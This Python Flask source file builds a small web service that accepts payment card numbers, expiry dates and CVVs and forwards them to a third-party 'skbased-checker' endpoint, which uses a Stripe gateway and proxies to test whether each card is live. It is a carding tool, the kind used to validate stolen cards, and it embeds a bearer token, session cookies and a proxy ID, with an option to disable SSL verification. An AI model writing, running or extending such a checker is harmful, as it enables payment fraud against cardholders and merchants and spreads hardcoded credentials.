from flask import Flask, request, jsonify, Response
import requests
import json

app = Flask(__name__)

# Keep your cookies and headers (update token if needed)
COOKIES = {
    'ph_phc_yJW1VjHGGwmCbbrtczfqqNxgBDbhlhOWcdzcIJEOTFE_posthog': '%7B%22%24device_id%22%3A%22019afc09-3bdd-7139-a80d-e3734ef74cf7%22%2C%22distinct_id%22%3A%22019afc09-3bdd-7139-a80d-e3734ef74cf7%22%2C%22%24sesid%22%3A%5B1769835093997%2C%22019c1250-2422-7f84-9b54-07fd62c41abd%22%2C1769833767917%5D%2C%22%24initial_person_info%22%3A%7B%22r%22%3A%22%24direct%22%2C%22u%22%3A%22https%3A%2F%2Fcyborx.net%2F%22%7D%7D',
}

HEADERS = {
    'authority': 'cyborx.net',
    'accept': 'application/json, text/plain, */*',
    'accept-language': 'en-US,en;q=0.9',
    'authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6IjExOTI0ODQ5NjkiLCJpYXQiOjE3Njk4MzUwOTUsImV4cCI6MTc2OTkyMTQ5NX0.QxEIN7SSYdg_HAqXNrM-UuiFpz8ghuWoJudo2z8L3Bo',
    'content-type': 'application/json',
    'origin': 'https://cyborx.net',
    'referer': 'https://cyborx.net/',
    'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
}

TARGET_URL = 'https://cyborx.net/api/skbased-checker/check'

# Keys to return (in this order)
RETURN_KEYS = ['success', 'result', 'response', 'timeTaken', 'gateway', 'api_name']

@app.route('/skbased', methods=['GET'])
def skbased():
    """
    GET /skbased?cc=<card>
    card format: number|MM|YYYY|CVV
    Example: /skbased?cc=4344554599646570|01|2028|610
    Returns JSON with only the fields:
    success, result, response, timeTaken, gateway, api_name
    If a field is missing -> null.
    On connection error -> result and response = "error", other fields = null.
    """
    cc = request.args.get('cc')
    if not cc:
        return jsonify({'error': 'Missing cc query parameter. Use format number|MM|YYYY|CVV'}), 400

    parts = cc.split('|')
    if len(parts) != 4:
        return jsonify({'error': 'Bad format. Expected number|MM|YYYY|CVV'}), 400

    card_number, month, year, cvv = parts

    if not (card_number.isdigit() and month.isdigit() and year.isdigit() and cvv.isdigit()):
        return jsonify({'error': 'All parts must be numeric'}), 400

    json_payload = {
        'cardNumber': card_number,
        'month': month,
        'year': year,
        'cvv': cvv,
        'gateway': 'STRIPE',
        'apiName': 'Stripe SK Based',
        'speed': 'slow',
        'sessionId': 'session_1769835094720_3m0afjkke',
        'useProxy': True,
        'proxyType': 'own',
        'selectedProxyId': 'uproxy_1769833965990_0_2s5x66',
        'sk': None,
        'charge_type': 'cvv',
        'currency': 'myr',
        'amount': 4,
    }

    # allow disabling SSL verification for testing: ?verify=false
    verify_param = request.args.get('verify', 'true').lower()
    verify_ssl = False if verify_param in ('false', '0', 'no') else True

    try:
        resp = requests.post(
            TARGET_URL,
            cookies=COOKIES,
            headers=HEADERS,
            json=json_payload,
            timeout=30,
            verify=verify_ssl
        )
    except requests.RequestException as exc:
        # Connection error / timeout / DNS / TLS error etc.
        out = {
            'success': False,
            'result': 'error',
            'response': str(exc),
            'timeTaken': None,
            'gateway': None,
            'api_name': None
        }
        pretty = json.dumps(out, indent=4, ensure_ascii=False)
        return Response(pretty, status=502, mimetype='application/json')

    # Try to parse JSON from upstream
    try:
        upstream = resp.json()
    except ValueError:
        # Not JSON: treat as error
        out = {
            'success': False,
            'result': 'error',
            'response': 'Upstream returned non-JSON response',
            'timeTaken': None,
            'gateway': None,
            'api_name': None
        }
        pretty = json.dumps(out, indent=4, ensure_ascii=False)
        return Response(pretty, status=502, mimetype='application/json')

    # Build output with only required keys. If a key not present -> null.
    out = {}
    for k in RETURN_KEYS:
        # use upstream.get(k) if exists, else None
        out[k] = upstream.get(k) if isinstance(upstream, dict) and k in upstream else None

    # If upstream indicated an error via HTTP status (like 5xx) but still returned JSON,
    # we keep the JSON fields as-is. The HTTP status of our response will mirror upstream.
    pretty = json.dumps(out, indent=4, ensure_ascii=False)
    return Response(pretty, status=resp.status_code, mimetype='application/json')


if __name__ == '__main__':
    # For production, run behind TLS (nginx) or provide ssl_context.
    app.run(host='0.0.0.0', port=5000, debug=False)    